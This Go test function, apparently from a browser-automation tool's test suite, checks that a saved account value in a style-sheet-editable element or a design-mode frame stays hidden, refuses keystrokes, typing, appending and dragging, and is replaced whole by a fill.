// so: an element a style sheet made editable (which is no contenteditable element) and a framed
// document in design mode are fields like any other. The saved value in them is hidden, takes no
// key (a chord that deletes a word included), and a fill replaces it whole.
func TestReviewEveryEditableElementIsAField(t *testing.T) {
	r := startRig(t)
	sec9AccountPages(r)
	saveAccount(r)
	for _, keys := range []string{"End Backspace", "x", "Control+Backspace", "Alt+Backspace", "Control+Delete", "Alt+Delete", "Meta+Backspace",
		"Shift+ArrowLeft", "Control+K", "Control+D", "Control+H"} {
		mustRefuseEdit(t, r, "a key in the element a style sheet made editable", "act", `{"action":"press","target":"#um","keys":"`+keys+`"}`)
	}
	mustRefuseEdit(t, r, "typing into it", "act", `{"action":"type","target":"#um","text":"q"}`)
	mustRefuseEdit(t, r, "appending to it", "fill", `{"target":"#um","value":"q","append":true}`)
	if _, res := r.call("act", `{"action":"drag","target":"#um","to":"#nick"}`); !res.IsError() {
		t.Error("a drag of its text was not refused")
	}
	// The document in design mode: with the focus in its frame, its body takes the keys.
	r.must("act", `{"action":"focus","target":"#dm"}`)
	for _, keys := range []string{"x", "Backspace", "Control+Backspace", "Alt+Backspace", "Control+Delete", "Meta+Backspace", "Control+K"} {
		mustRefuseEdit(t, r, "a key in the document in design mode", "act", `{"action":"press","keys":"`+keys+`"}`)
	}
	if text, res := r.call("act", `{"action":"type","text":"q"}`); !res.IsError() {
		t.Errorf("typing into the document in design mode was not refused:\n%s", text)
	}
	snap := r.must("snapshot", `{"mode":"full"}`)
	if !strings.Contains(snap, "Styled") {
		t.Errorf("the styled field is not in the snapshot:\n%s", snap)
	}
	noRun(t, r, "after the refused edits")
	// A fill replaces the styled field's text whole; it is then the tool's own.
	r.must("fill", `{"target":"#um","value":"plain words"}`)
	r.must("act", `{"action":"press","target":"#um","keys":"End Backspace"}`)
	if snap := r.must("snapshot", `{"mode":"full"}`); !strings.Contains(snap, "plain word") || strings.Contains(snap, "plain words") {
		t.Errorf("the styled field the tool filled is not shown or not editable:\n%s", snap)
	}
	noRun(t, r, "after the fill")
}
